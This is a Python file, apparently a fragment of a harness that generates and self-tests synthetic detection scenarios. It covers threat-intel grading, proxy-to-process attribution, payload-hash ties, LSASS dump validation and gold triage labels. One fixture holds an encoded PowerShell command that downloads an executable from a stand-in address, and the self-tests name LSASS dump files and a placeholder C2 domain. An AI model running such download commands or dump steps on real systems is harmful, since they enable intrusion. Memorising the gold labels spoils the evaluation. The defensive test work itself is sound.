    refs += [x["applies_to"] for x in s["context_applicability"]] + list(s.get("contextual_features_not_red_flags", {}))
    bad = [r for r in refs if r not in U]
    assert not bad, f"{sid}: references not in this scenario: {bad}"


for s in S:
    validate_scenario(s)
    s["content_sha256"] = hashlib.sha256(json.dumps({k: v for k, v in s.items() if k != "content_sha256"},
                                                    sort_keys=True).encode("utf-8")).hexdigest()

DOC = {"status": "DRAFT_FOR_INDEPENDENT_REVIEW", "revision": "v8", "design_revision": "rev 4.8",
       "role": ("development / policy-validation cases (approved option A). NOT confirmatory held-out data: written together with "
                "the policies; D0 reproduces every expected verdict."),
       "supersedes": "qwen_roles_drafts_v7.json (kept unchanged; v0-v6 also kept)",
       "authored_by": "AI assistant (Claude), 2026-11-30; v8 reconciliation of D4's triage gold, 2026-12-22",
       "use_restrictions": "never used for prompt, taxonomy or aggregation tuning",
       "policy_versions": POLICY_VERSIONS,
       "taxonomy": TAXONOMY,
       "configmgr_sources_checked": [CM_SCRIPTS, CM_LOGS],
       "address_convention": "RFC 5737 documentation ranges stand in for public internet addresses",
       "assumptions_register": {s["draft_id"]: s["assumptions"] for s in S if "assumptions" in s},
       "field_provenance_report": None,   # filled below from the context records
       "telemetry_field_register": {f"{prov_}|{eid}": fields for (prov_, eid), fields in TELEMETRY_FIELDS.items()},
       "telemetry_fields_forbidden": {f"{prov_}|{eid}": sorted(v) for (prov_, eid), v in FORBIDDEN_NATIVE.items()},
       "summary": {"gold": {s["draft_id"]: s["gold"] for s in S},
                   "verdict_label_sensitive_c4_vs_c1": [s["draft_id"] for s in S if s["label_sensitivity"]["verdict_c4_vs_c1"] == "SENSITIVE"],
                   "d0_equals_gold": sum(s["label_sensitivity"]["d0_equals_gold"] for s in S),
                   "c4_can_beat_d0": sum(s["label_sensitivity"]["c4_can_beat_d0"] for s in S)},
       "scenarios": S}
def field_provenance_report() -> dict:
    """Per context record: field count by provenance class, and every field that rests on an assumption."""
    rep = {}
    for s in S:
        for c in s["context_records"]:
            for u in c["event_uids"]:
                e = next(x for x in s["events"] if x["event_uid"] == u)
                fp = e["metadata"]["field_provenance"]
                counts = {p.rstrip(":"): sum(v.startswith(p) for v in fp.values()) for p in PROVENANCE_PREFIXES}
                rep[u] = {"kind": e["category"], "counts": counts,
                          "assumed_fields": sorted(k for k, v in fp.items() if v.startswith("assumed:")),
                          "aegis_derived_fields": sorted(k for k, v in fp.items() if v.startswith("aegis_derived:"))}
    return rep


DOC["field_provenance_report"] = field_provenance_report()
TEXT = json.dumps(DOC, indent=1, ensure_ascii=False) + "\n"


def check_prior_versions() -> None:
    for name, prefix in PRIOR.items():
        h = hashlib.sha256((HERE / name).read_bytes()).hexdigest()
        assert h.startswith(prefix), f"prior draft {name} changed (sha256 {h[:16]} != {prefix}); refusing to continue"


D4_CHANGED_KEYS = {"gold", "triage_path", "what_would_change", "changes_from_v7", "content_sha256"}


def check_only_d4_changed_from_v7() -> None:
    """v8 differs from the preserved v7 file in draft D4's gold triage and narrative only: D1, D2, D3 and D5 are byte-for-byte equal
    as JSON objects, the taxonomy and every event of D4 are equal, and D4's only changed fields are D4_CHANGED_KEYS."""
    v7 = json.loads((HERE / "qwen_roles_drafts_v7.json").read_text(encoding="utf-8"))
    v8 = json.loads(TEXT)
    assert v8["taxonomy"] == v7["taxonomy"], "taxonomy differs from v7"
    assert len(v8["scenarios"]) == len(v7["scenarios"]) == 5
    for i, (a, b) in enumerate(zip(v7["scenarios"], v8["scenarios"])):
        if i != 3:
            assert a == b, f"draft D{i + 1} differs from v7 (only D4 may change)"
            continue
        assert a["draft_id"] == b["draft_id"] and a["events"] == b["events"], "D4 identifier or events differ from v7"
        diff = {k for k in set(a) | set(b) if a.get(k) != b.get(k)}
        assert diff == D4_CHANGED_KEYS, f"D4 changed fields {sorted(diff)} != {sorted(D4_CHANGED_KEYS)}"
        assert (a["gold"]["triage_priority"], b["gold"]["triage_priority"]) == ("high", "medium")
        assert {k: v for k, v in a["gold"].items() if k != "triage_priority"} == {k: v for k, v in b["gold"].items() if k != "triage_priority"}


def write_guarded(path: Path, data: bytes, force: bool) -> None:
    assert path.name not in PRIOR, f"refusing to write a prior draft version: {path.name}"
    old = path.read_bytes() if path.exists() else None
    if old is not None and old != data and not force:
        raise SystemExit(f"REFUSING: {path.name} exists with different content; review the diff and rerun with --force")
    path.write_bytes(data)


def _edr(uid_ds, n, t, guid, path, hsh, **extra):
    md = {"edr_product": "ExampleEDR", "field_doc_ref": "assumed: vendor field reference (synthetic test record)",
          "hash_algorithm": "SHA256", "hash": hsh, "target_path": path, "event_time": t, "process_guid": guid}
    md.update(extra)
    return {"event_uid": f"{uid_ds}:{n}", "dataset": uid_ds, "record_ref": f"t#{n}", "timestamp": t, "hostname": "ws44",
            "provider": "ExampleEDR", "category": "edr_file", "metadata": md}


def row_8g_construction() -> dict:
    """Both variants must be reachable: [Sysmon 29] (a PE download; not EDR-dependent; still subject to the unverified Sysmon field
    names, blocker B-1) and [EDR] (EDR-dependent: specification only, excluded from held-out authoring by decision 4)."""
    out = {}
    for variant in ("Sysmon 29", "EDR"):
        for k, v in _row_8g_variant(variant).items():
            out[f"[{variant}] {k}"] = v
    return out


def _row_8g_variant(variant: str) -> dict:
    """Reachability of decision-table row 8g: a FULL-authorised download whose destination AND tied payload hash both match
    corroboration-grade TI about the same behaviour instance. Returns the facts; the audit requires every one to be True."""
    dsx = "row8g"
    fname = "agent.exe" if variant == "Sysmon 29" else "agent.msi"
    tpath = "C:\\ProgramData\\Agent\\" + fname
    script = f"(New-Object Net.WebClient).DownloadFile('http://198.51.100.60/{fname}','{tpath}')"
    cmd = "powershell.exe -NoProfile -EncodedCommand " + b64ps(script)
    guid = "{11111111-2222-3333-4444-555555555555}"
    hsh = sha("agent.msi bytes")
    change = {"event_uid": f"{dsx}:1", "dataset": dsx, "record_ref": "r#1", "timestamp": "2026-04-01T08:00:00Z", "provider": "ITSM",
              "category": "change_record",
              "metadata": {"change_id": "CHG-3001", "status": "approved", "window_start": "2026-04-02T08:00:00Z",
                           "window_end": "2026-04-02T12:00:00Z", "scope_hosts": ["ws44"], "scope_principals": ["NT AUTHORITY\\SYSTEM"],
                           "mechanism": "ConfigMgr Run Scripts", "mechanism_images": ["ccmexec.exe"],
                           "approved_actions": [{"action_type": "script_execution", "approved_content_ref": "CHG-3001/ATT-1",
                                                 "content_sha256_derived": sha(script), "approved_destinations": ["198.51.100.60"],
                                                 "approved_paths": [tpath]}]}}
    content = {"event_uid": f"{dsx}:2", "dataset": dsx, "record_ref": "r#2", "timestamp": "2026-04-01T08:00:00Z", "provider": "ITSM attachment",
               "category": "approved_script_content",
               "metadata": {"attachment_id": "CHG-3001/ATT-1", "attached_to_change": "CHG-3001", "script_text": script,
                            "script_text_sha256_derived": sha(script)}}
    proc = {"event_uid": f"{dsx}:3", "dataset": dsx, "record_ref": "r#3", "timestamp": "2026-04-02T09:00:00Z", "event_id": 1,
            "hostname": "ws44", "username": "NT AUTHORITY\\SYSTEM", "process_name": PS, "process_id": 5100, "parent_process": CCM,
            "parent_process_id": 2000, "command_line": cmd, "provider": SYSMON, "channel": "Microsoft-Windows-Sysmon/Operational",
            "category": "process_creation", "metadata": {"EventRecordID": 1, "ProcessGuid": guid}}
    net = {"event_uid": f"{dsx}:4", "dataset": dsx, "record_ref": "r#4", "timestamp": "2026-04-02T09:00:02Z", "event_id": 3,
           "hostname": "ws44", "process_name": PS, "process_id": 5100, "source_ip": "10.30.4.44", "dest_ip": "198.51.100.60",
           "dest_port": 80, "provider": SYSMON, "channel": "Microsoft-Windows-Sysmon/Operational", "category": "network_connection",
           "metadata": {"EventRecordID": 2, "ProcessGuid": guid}}
    pxy = {"event_uid": f"{dsx}:5", "dataset": dsx, "record_ref": "r#5", "timestamp": "2026-04-02T09:00:03Z", "source_ip": "10.30.4.44",
           "dest_ip": "198.51.100.60", "dest_port": 80, "provider": "WebProxy", "category": "proxy_http",
           "metadata": {"source_record_id": "p1", "method": "GET", "url": f"http://198.51.100.60/{fname}", "status": 200, "bytes_received": 90112}}
    if variant == "EDR":
        edr = _edr(dsx, 6, "2026-04-02T09:00:05Z", guid, tpath, hsh)
    else:
        edr = {"event_uid": f"{dsx}:6", "dataset": dsx, "record_ref": "r#6", "timestamp": "2026-04-02T09:00:05Z", "event_id": 29,
               "hostname": "ws44", "process_name": PS, "process_id": 5100, "provider": SYSMON,
               "channel": "Microsoft-Windows-Sysmon/Operational", "category": "file_executable",
               "metadata": {"EventRecordID": 3, "ProcessGuid": guid, "TargetFilename": tpath, "Hashes": "SHA256=" + hsh.upper()}}
    evs = [change, content, proc, net, pxy, edr]

    def ti(ind, itype, on, ev):
        return {"metadata": {"feed": "isac-feed", "indicator": ind, "indicator_type": itype, "match_type": "exact", "matched_on": on,
                             "matched_event": ev, "first_seen": "2026-03-01", "first_seen_kind": "original_observation",
                             "first_seen_ref": "isac report 77", "last_seen": "2026-03-20", "confidence": "medium",
                             "source_reliability": "isac", "shared_infrastructure": False, "finding_basis": "external_report"}}
    cov, dims = change_applicability(change, proc, contents=[content])
    tied = payload_hash_tied(edr, evs)
    t_dest = ti_tier(ti("198.51.100.60", "ipv4", "observed_connection", net["event_uid"]), net)
    t_hash = ti_tier(ti(hsh, "sha256", "observed_file_hash", edr["event_uid"]), edr, evs)
    st = activity_states(proc, evs)
    return {"local download FULL-covered (explained)": cov == "FULL",
            "destination and path are entailed by the approved text": "198.51.100.60" in script and fname in script,
            "transfer confirmed by the separate proxy record": st["transfer_confirmed"] and edr["event_uid"] not in st["transfer_evidence_uids"],
            "payload hash tied (non-circular)": tied[0],
            "destination TI is corroboration-grade medium": t_dest[0] == "medium" and t_dest[2] == "corroboration_grade",
            "hash TI is corroboration-grade medium": t_hash[0] == "medium" and t_hash[2] == "corroboration_grade",
            "both TI observations concern the same behaviour instance (same process flow and its transferred content)":
                process_identity(net, evs) == process_identity(proc, evs) and content_hash_record(edr)["guid"] == guid}


def source_semantic_checks() -> list:
    """Source-semantic and evidence-independence checks shared by --selftest and --audit-doc. Each item: (name, got, want)."""
    out = []
    E4, E5 = S[3]["events"], S[4]["events"]
    ds5 = S[4]["draft_id"]
    guid5 = E5[1]["metadata"]["ProcessGuid"]
    # ---- TI evidence independence and first-seen provenance (fail closed)
    t = copy.deepcopy(E4[3]); t["metadata"].update(source_reliability="isac", shared_infrastructure=False)
    out.append(("ipv4: vetted, unshared, external, original first-seen before the event -> medium corroboration grade",
                ti_tier(t, E4[2])[::2], ("medium", "corroboration_grade")))
    for field, val, label in [("finding_basis", "internal_detection", "finding derived from our own detection"),
                              ("first_seen", "2026-03-21", "first seen after the evaluated connection"),
                              ("first_seen_kind", "feed_ingestion", "first_seen is feed-ingestion time"),
                              ("first_seen_kind", "aggregator_republication", "first_seen is an aggregator's republication time"),
                              ("first_seen_kind", "aegis_import", "first_seen is AEGIS import time"),
                              ("first_seen_kind", "copied_from_other_feed", "first_seen copied from another feed"),
                              ("first_seen_ref", "", "no reference to the original source record")]:
        tt = copy.deepcopy(t); tt["metadata"][field] = val
        out.append((f"TI fails closed: {label} -> low", ti_tier(tt, E4[2])[0], "low"))
    for field in ("finding_basis", "first_seen_kind", "first_seen_ref"):
        tt = copy.deepcopy(t); del tt["metadata"][field]
        out.append((f"TI fails closed: {field} missing -> low", ti_tier(tt, E4[2])[0], "low"))
    # ---- indicator types: ipv4 exact only; domain / ipv6 / malformed are unsupported
    tt = copy.deepcopy(t); tt["metadata"]["indicator"] = "198.51.100.201"
    out.append(("ipv4: different address -> low", ti_tier(tt, E4[2])[0], "low"))
    tt = copy.deepcopy(t); tt["metadata"]["indicator"] = "198.51.100.0/24"
    out.append(("ipv4: CIDR is never an exact match -> low", ti_tier(tt, E4[2])[0], "low"))
    tt = copy.deepcopy(t); tt["metadata"]["indicator"] = "198.51.100.2OO"
    out.append(("ipv4: malformed indicator -> low", ti_tier(tt, E4[2])[0], "low"))
    tt = copy.deepcopy(t); tt["metadata"].update(indicator_type="domain", indicator="c2.example.net")
    out.append(("domain indicator: unsupported in this experiment -> low", ti_tier(tt, E4[2])[0], "low"))
    tt = copy.deepcopy(t); tt["metadata"].update(indicator_type="ipv6", indicator="2001:db8::1")
    out.append(("ipv6 indicator: unsupported -> low", ti_tier(tt, E4[2])[0], "low"))
    tt = copy.deepcopy(t); tt["metadata"]["matched_event"] = E4[1]["event_uid"]
    out.append(("ipv4: matched_event is not the connection record -> low", ti_tier(tt, E4[2])[0], "low"))
    # ---- content-hash records and the non-circular tie (draft 5 + synthetic records)
    hsh = sha("inv.ps1 bytes")
    path5 = "C:\\Users\\Public\\inv.ps1"
    good = _edr(ds5, 90, "2026-03-22T10:21:11Z", guid5, path5, hsh)
    out.append(("EDR record with documented fields, same PI, named path, after the proxy transfer -> tied",
                payload_hash_tied(good, E5 + [good]), (True, "tied")))
    no_proxy = [e for e in E5 if e.get("category") != "proxy_http"]
    out.append(("only the hash record exists (no proxy transfer record) -> not tied",
                payload_hash_tied(good, no_proxy + [good])[0], False))
    out.append(("only the hash record exists -> transfer NOT confirmed (hash never confirms transfer)",
                activity_states(E5[1], no_proxy + [good])["transfer_confirmed"], False))
    sole = copy.deepcopy(good); sole["metadata"].update(status=200, bytes_received=4812, url="http://198.51.100.23/inv.ps1")
    out.append(("hash record dressed as the sole transfer record -> transfer not confirmed and not tied",
                (activity_states(E5[1], no_proxy + [sole])["transfer_confirmed"], payload_hash_tied(sole, no_proxy + [sole])[0]),
                (False, False)))
    early = _edr(ds5, 91, "2026-03-22T10:21:08Z", guid5, path5, hsh)
    out.append(("hash record precedes the confirmed transfer -> not tied", payload_hash_tied(early, E5 + [early])[0], False))
    other_pi = _edr(ds5, 92, "2026-03-22T10:21:11Z", "{99999999-0000-0000-0000-000000000000}", path5, hsh)
    out.append(("hash record of a different process instance -> not tied", payload_hash_tied(other_pi, E5 + [other_pi])[0], False))
    other_path = _edr(ds5, 93, "2026-03-22T10:21:11Z", guid5, "C:\\Users\\Public\\other.ps1", hsh)
    out.append(("hash record of a different path -> not tied", payload_hash_tied(other_path, E5 + [other_path])[0], False))
    no_attr = copy.deepcopy(good); no_attr["metadata"]["process_guid"] = ""
    out.append(("hash record without process attribution -> not tied", payload_hash_tied(no_attr, E5 + [no_attr])[0], False))
    for label, upd in [("algorithm MD5", {"hash_algorithm": "MD5"}), ("hash not 64 hex digits", {"hash": "abc123"}),
                       ("non-hex hash", {"hash": "z" * 64}), ("missing field_doc_ref", {"field_doc_ref": ""}),
                       ("unparsable event_time", {"event_time": "yesterday"})]:
        bad = copy.deepcopy(good); bad["metadata"].update(upd)
        out.append((f"malformed EDR hash record ({label}) -> not tied", payload_hash_tied(bad, E5 + [bad])[0], False))
    sys29 = {"event_uid": f"{ds5}:94", "dataset": ds5, "record_ref": "t#94", "timestamp": "2026-03-22T10:21:11Z", "event_id": 29,
             "hostname": "ws44", "provider": SYSMON, "channel": "Microsoft-Windows-Sysmon/Operational", "category": "file_executable",
             "metadata": {"EventRecordID": 990415, "ProcessGuid": guid5, "TargetFilename": path5, "Hashes": "SHA256=" + hsh.upper()}}
    out.append(("Sysmon 29 (PE files only) for a .ps1 path -> inadmissible", content_hash_record(sys29), None))
    sys29pe = copy.deepcopy(sys29); sys29pe["metadata"]["TargetFilename"] = "C:\\Users\\Public\\inv.exe"
    out.append(("Sysmon 29 for a PE path -> admissible content-hash record", content_hash_record(sys29pe) is not None, True))
    sys15 = copy.deepcopy(sys29); sys15["event_id"] = 15; sys15["metadata"] = {"EventRecordID": 990416, "ProcessGuid": guid5,
                                                                              "TargetFilename": path5, "Hash": "MD5=" + "a" * 32}
    out.append(("Sysmon 15 whose hash field has no SHA256 entry -> inadmissible", content_hash_record(sys15), None))
    sys11 = copy.deepcopy(E5[4])
    out.append(("Sysmon 11 FileCreate (no hash, no size) -> never a hash record", content_hash_record(sys11), None))
    th = {"metadata": {"feed": "f", "indicator": hsh, "indicator_type": "sha256", "match_type": "exact", "matched_on": "observed_file_hash",
                       "matched_event": good["event_uid"], "first_seen": "2026-03-01", "first_seen_kind": "original_observation",
                       "first_seen_ref": "report 12", "last_seen": "2026-03-20", "confidence": "high", "source_reliability": "isac",
                       "shared_infrastructure": False, "finding_basis": "external_report"}}
    out.append(("sha256: high TI on the tied payload hash -> high (S2, known malicious content)", ti_tier(th, good, E5 + [good])[0], "high"))
    out.append(("sha256: same TI on an untied record (no proxy transfer) -> low", ti_tier(th, good, no_proxy + [good])[0], "low"))
    thb = copy.deepcopy(th); thb["metadata"]["indicator"] = hsh[:-1] + "0" if hsh[-1] != "0" else hsh[:-1] + "1"
    out.append(("sha256: different hash value -> low", ti_tier(thb, good, E5 + [good])[0], "low"))
    thm = copy.deepcopy(th); thm["metadata"]["indicator"] = "not-a-hash"
    out.append(("sha256: malformed indicator -> low", ti_tier(thm, good, E5 + [good])[0], "low"))
    # ---- proxy-to-process attribution fails closed (decision 6)
    px = E5[3]
    out.append(("proxy record with exactly one candidate process -> attributed", proxy_attribution(px, E5) == process_identity(E5[1], E5), True))
    rival = dict(copy.deepcopy(E5[2]), event_uid=f"{ds5}:95", record_ref="t#95", process_name="C:\\Windows\\System32\\curl.exe",
                 process_id=7777)
    rival["metadata"] = {"EventRecordID": 990417, "ProcessGuid": "{77777777-0000-0000-0000-000000000000}"}
    amb = E5 + [rival]
    out.append(("second process with a flow on the same 5-tuple within 5 s -> proxy unattributed", proxy_attribution(px, amb), None))
    st_amb = activity_states(E5[1], amb)
    out.append(("ambiguous proxy attribution -> transfer NOT confirmed; download still attempted via the PI's own connection",
                (st_amb["transfer_confirmed"], st_amb["download_attempted"], px["event_uid"] in st_amb["unattributed_proxy_uids"]),
                (False, True, True)))
    no_conn = [e for e in E5 if e.get("category") != "network_connection"]
    st_nc = activity_states(E5[1], no_conn)
    out.append(("proxy record with no process connection at all -> unattributed: neither attempted nor confirmed",
                (st_nc["download_attempted"], st_nc["transfer_confirmed"]), (False, False)))
    wrong_port = copy.deepcopy(px); wrong_port["dest_port"] = 8080
    out.append(("proxy record on another destination port -> unattributed", proxy_attribution(wrong_port, E5 + [wrong_port]), None))
    late = copy.deepcopy(px); late["timestamp"] = "2026-03-22T10:21:20Z"
    out.append(("proxy record more than 5 s from the connection -> unattributed", proxy_attribution(late, E5 + [late]), None))
    tied_amb = payload_hash_tied(_edr(ds5, 96, "2026-03-22T10:21:11Z", guid5, path5, hsh), amb + [_edr(ds5, 96, "2026-03-22T10:21:11Z", guid5, path5, hsh)])
    out.append(("ambiguous proxy attribution -> no payload-hash tie (no independent transfer confirmation)", tied_amb[0], False))
    st5 = activity_states(E5[1], E5)
    out.append(("draft 5: file created and content hash recorded are separate states from transfer confirmed",
                (st5["transfer_confirmed"], st5["file_created"], st5["content_hash_recorded"], st5["execution_observed"]),
                (True, True, False, False)))
    # ---- validated LSASS dump artifact (COMP-1.5)
    sg, st_ = "{aaaaaaaa-0000-0000-0000-000000000001}", "2026-03-22T10:00:00Z"
    dump = _edr("x", 1, "2026-03-22T10:00:05Z", sg, "C:\\Windows\\Temp\\lsass.dmp", sha("dump"), file_size=48234496,
                file_type="windows_minidump", file_type_basis="content_signature_MDMP")
    out.append(("validated dump: EDR record, same S1 process, size > 0, MDMP content signature, after access -> validated",
                validated_dump_artifact(dump, sg, st_), True))
    for label, upd in [("type from the .dmp extension only", {"file_type_basis": "file_extension"}),
                       ("size 0", {"file_size": 0}), ("unknown file type", {"file_type": "unknown"}),
                       ("other process instance", {"process_guid": "{bbbbbbbb-0000-0000-0000-000000000002}"}),
                       ("recorded before the access", {"event_time": "2026-03-22T09:59:00Z"}), ("no size field", {"file_size": None})]:
        d = copy.deepcopy(dump); d["metadata"].update(upd)
        out.append((f"dump not validated: {label}", validated_dump_artifact(d, sg, st_), False))
    s11 = {"category": "file_creation", "metadata": {"TargetFilename": "C:\\Windows\\Temp\\lsass.dmp", "ProcessGuid": sg}}
    out.append(("dump not validated: Sysmon 11 FileCreate of lsass.dmp (filename only)", validated_dump_artifact(s11, sg, st_), False))
    # ---- row 8g reachability
    facts = row_8g_construction()
    out.append(("row 8g construction is reachable (all facts hold)", all(facts.values()), True))
    return out


def selftest() -> None:
    """Negative tests (each corrupted copy must be rejected) and positive identity tests. Writes only to a temp directory."""
    s0, s2 = S[4], S[1]
    cases = []
    c = copy.deepcopy(s0); c["events"][1]["hostnme"] = "ws44"; cases.append(("unknown event key (silent field loss)", c))
    c = copy.deepcopy(s0); c["events"][1]["process_id"] = "not-an-int"; cases.append(("schema type violation", c))
    c = copy.deepcopy(s0); c["evidence_for"][0]["refs"] = [f"{S[0]['draft_id']}:1"]; cases.append(("foreign reference", c))
    c = copy.deepcopy(s0); c["telemetry_groups"][2]["event_uids"] = []; cases.append(("partition broken", c))
    c = copy.deepcopy(s0); c["events"].append(dict(copy.deepcopy(c["events"][2]), event_uid=f"{s0['draft_id']}:99",
                                                   record_ref="reingest.jsonl#1"))
    c["telemetry_groups"][1]["event_uids"].append(f"{s0['draft_id']}:99"); cases.append(("re-ingested duplicate record", c))
    c = copy.deepcopy(s0); c["events"][2]["metadata"]["EventRecordID"] = 990411
    c["events"][2]["channel"] = c["events"][1]["channel"]; c["events"][2]["provider"] = c["events"][1]["provider"]
    cases.append(("record-identity collision (same computer/channel/provider/EventRecordID, different content)", c))
    c = copy.deepcopy(s0); c["telemetry_groups"][0]["expected_labels"] = ["malware_beacon"]; cases.append(("label outside taxonomy", c))
    c = copy.deepcopy(s0); c["gold"]["verdict"] = "suspicious"; cases.append(("invalid gold enum", c))
    c = copy.deepcopy(s0); c["gold"]["compromise_assessment"] = "probable"; cases.append(("compromise level without malicious verdict", c))
    c = copy.deepcopy(s0); del c["telemetry_gaps"]; cases.append(("missing analysis section", c))
    c = copy.deepcopy(s0); c["telemetry_groups"][0]["event_uids"].append(c["context_records"][0]["event_uids"][0])
    c["context_records"] = []; cases.append(("context record inside a telemetry group", c))
    c = copy.deepcopy(s0); c["events"][1]["timestamp"] = "2026-03-22T10:21:07"; cases.append(("timezone-less timestamp", c))
    c = copy.deepcopy(s2); c["events"][2]["metadata"]["ScriptGuid"] = "5C1F2A9E"
    c["events"][2]["metadata"]["field_provenance"]["ScriptGuid"] = "documented: Scripts.log field"
    cases.append(("undocumented field claimed as a documented ConfigMgr field", c))
    c = copy.deepcopy(s2); del c["events"][0]["metadata"]["field_provenance"]["mechanism_images"]
    cases.append(("context field without declared provenance", c))
    c = copy.deepcopy(s2); c["events"][2]["metadata"]["ScriptHash"] = "ab12"
    c["events"][2]["metadata"]["field_provenance"]["ScriptHash"] = "aegis_derived: claimed derived"
    cases.append(("script hash field on Scripts.log activity even when declared derived", c))
    c = copy.deepcopy(s2); c["events"][1]["metadata"]["content_sha256"] = "ab12"
    c["events"][1]["metadata"]["field_provenance"]["content_sha256"] = "documented: approval content hash"
    cases.append(("hash field on a ConfigMgr approval record claimed as documented", c))
    c = copy.deepcopy(s2); c["events"][6]["metadata"]["script_text"] += " ; Remove-Item C:\\x"
    cases.append(("approved-content export whose derived hash does not recompute", c))
    c = copy.deepcopy(s2); c["events"][6]["metadata"]["field_provenance"]["script_text"] = "documented: approver export"
    cases.append(("approved-content export claimed as documented (approver view/export is not documented)", c))
    c = copy.deepcopy(s0); c["gold"]["triage_priority"] = "medium"; c["gold"]["verdict"] = "malicious"
    c["gold"]["compromise_assessment"] = "attempted"; cases.append(("malicious below high without attempted-only P1 (D-17)", c))
    c = copy.deepcopy(s2); c["gold"]["triage_priority"] = "high"; cases.append(("benign with non-low triage", c))
    c = copy.deepcopy(S[3]); c["events"][1]["metadata"]["SignatureStatus"] = "Valid"
    cases.append(("signature field on a Sysmon 1 record (not native)", c))
    c = copy.deepcopy(S[2]); c["events"][0]["metadata"]["CommandLineTruncated"] = True
    cases.append(("CommandLineTruncated on a 4688 record (AEGIS-derived fact presented as native)", c))
    c = copy.deepcopy(s0); c["events"][1]["metadata"]["Hashes"] = "SHA256=" + "a" * 64
    cases.append(("unregistered native field on a Sysmon 1 record", c))
    ok = True
    for name, bad in cases:
        try:
            validate_scenario(bad)
            print("FAIL (accepted):", name); ok = False
        except Exception as ex:  # noqa: BLE001 - pydantic ValidationError or AssertionError
            print("PASS (rejected):", name, "->", type(ex).__name__)
    # positive identity tests: EventRecordID alone is not an identity; 4688 + Sysmon 1 merge only when all keys match
    a = S[4]["events"][1]; b = dict(copy.deepcopy(a), channel="Security", provider="Microsoft-Windows-Security-Auditing")
    r = duplicate_status(a, b); print("PASS" if r == "distinct" else "FAIL", "(same EventRecordID, different channel/provider -> distinct):", r)
    ok &= r == "distinct"
    s1 = dict(copy.deepcopy(a), event_id=1); s4688 = dict(copy.deepcopy(a), event_id=4688, channel="Security",
                                                          provider="Microsoft-Windows-Security-Auditing", timestamp="2026-03-22T10:21:08Z")
    m1 = same_process_start(s1, s4688)
    m2 = same_process_start(s1, dict(s4688, parent_process_id=9999))
    m3 = same_process_start(s1, dict(s4688, timestamp="2026-03-22T10:21:12Z"))
    print("PASS" if (m1, m2, m3) == (True, False, False) else "FAIL", "(4688<->Sysmon 1 merge: all keys / parent differs / dt 5 s):", (m1, m2, m3))
    ok &= (m1, m2, m3) == (True, False, False)
    t = copy.deepcopy(S[3]["events"][3]); del t["metadata"]["confidence"]
    r = ti_tier(t, S[3]["events"][2])[0]; print("PASS" if r == "low" else "FAIL", "(malformed TI record -> low):", r); ok &= r == "low"
    lst = copy.deepcopy(S[3]["events"][4]); lst["metadata"]["covers_versions"] = ["9.4"]; lst["metadata"]["source"] = "forum_post"
    r = endpoint_list_applicability(lst, S[3]["events"][2], S[3]["events"][1])[0]
    print("PASS" if r == "NOT_COVERING" else "FAIL", "(non-authentic vendor list -> NOT_COVERING):", r); ok &= r == "NOT_COVERING"
    # R-4 TI grading: vetted + explicitly unshared -> corroboration grade; unknown sharing stays unverified
    t = copy.deepcopy(S[3]["events"][3]); t["metadata"]["source_reliability"] = "isac"
    g1 = ti_tier(t, S[3]["events"][2])[2]; t["metadata"]["shared_infrastructure"] = False; g2 = ti_tier(t, S[3]["events"][2])[2]
    print("PASS" if (g1, g2) == ("unverified", "corroboration_grade") else "FAIL", "(TI grade: isac+sharing unknown / isac+unshared):", (g1, g2))
    ok &= (g1, g2) == ("unverified", "corroboration_grade")

    # ConfigMgr linkage (CTX-1.5): exact identity only through runtime content == approved export reached by attachment reference
    E2 = S[1]["events"]

    def cm(change=None, proc=None, approvals=None, contents=None):
        return change_applicability(change or E2[0], proc or E2[3], approvals=approvals if approvals is not None else [E2[1]],
                                    statuses=[E2[5]], contents=contents if contents is not None else [E2[6]])
    expect = []
    dup = copy.deepcopy(E2[1]); dup["metadata"].update(approval_state="Denied", author="CORP\\mallory", approver="CORP\\asmith")
    r = cm(approvals=[E2[1], dup]); expect.append(("duplicate-name Denied script beside the approved one -> FULL, name-level only",
                                                   (r[0], r[1]["product_approval_corroborating"], r[1]["same_name_approval_records"]),
                                                   ("FULL", "name_consistent_not_exact", 2)))
    r = cm(approvals=[dup]); expect.append(("only a Denied script of that name -> corroboration contradicts", r[0], "CONTRADICTED"))
    self_ok = copy.deepcopy(E2[1]); self_ok["metadata"]["approver"] = self_ok["metadata"]["author"]
    r = cm(approvals=[self_ok]); expect.append(("only a self-approved script of that name -> CONTRADICTED", r[0], "CONTRADICTED"))
    filep = dict(copy.deepcopy(E2[3]), command_line=r"powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\CCM\ScriptStore\inv.ps1")
    r = cm(proc=filep); expect.append(("executed content not visible (file launch, no 4104) -> PARTIAL", (r[0], r[1]["action"]),
                                       ("PARTIAL", "not_observable")))
    other = dict(copy.deepcopy(E2[3]), command_line="powershell.exe -NoProfile -EncodedCommand " + b64ps("Get-Service | Stop-Service"))
    r = cm(proc=other); expect.append(("executed content differs from the approved export -> CONTRADICTED", (r[0], r[1]["action"]),
                                       ("CONTRADICTED", "mismatch")))
    noref = copy.deepcopy(E2[0]); del noref["metadata"]["approved_actions"][0]["approved_content_ref"]
    r = cm(change=noref); expect.append(("approved action reachable only by script name -> DEFECTIVE (never FULL)", (r[0], r[1]["action"]),
                                         ("DEFECTIVE", "defective")))
    r = cm(contents=[]); expect.append(("approved export missing -> DEFECTIVE", r[0], "DEFECTIVE"))
    r = cm(contents=[E2[6], copy.deepcopy(E2[6])]); expect.append(("two exports under one attachment reference -> DEFECTIVE", r[0], "DEFECTIVE"))
    same_prov = dict(copy.deepcopy(E2[3]), provider="ITSM")
    r = cm(proc=same_prov); expect.append(("agreeing 'telemetry' from the context provider itself -> not FULL (R-7)",
                                           (r[0], r[1]["independent_telemetry"]), ("PARTIAL", "not_observable")))
    expect += source_semantic_checks()
    for name, got, want in expect:
        print("PASS" if got == want else "FAIL", f"({name}):", got); ok &= got == want
    with tempfile.TemporaryDirectory() as d:
        p = Path(d) / OUT.name; p.write_bytes(b"different")
        try:
            write_guarded(p, b"new", force=False); print("FAIL (overwrote without --force)"); ok = False
        except SystemExit:
            print("PASS (refused overwrite without --force)")
        for prior in PRIOR:
            try:
                write_guarded(Path(d) / prior, b"x", force=True); print("FAIL (wrote a prior version)", prior); ok = False
            except AssertionError:
                print("PASS (refused to write prior version even with --force):", prior)
    if not ok:
        raise SystemExit("SELFTEST FAILED")
    print("SELFTEST OK")


POLICY_TOKEN = re.compile(r"\b(PROV|CTX|AGG|COMP|TRIAGE|DL)-(\d+\.\d+)\b")
CURRENT_BY_FAMILY = {v.split("-")[0]: v for k, v in POLICY_VERSIONS.items() if k != "status"}
REVIEW_DOC = ROOT / "docs" / "policy_table_review_rev4_8.md"
TRIAGE_ORDER = ("low", "medium", "high", "critical")


def md_table(text: str, heading: str) -> list[list[str]]:
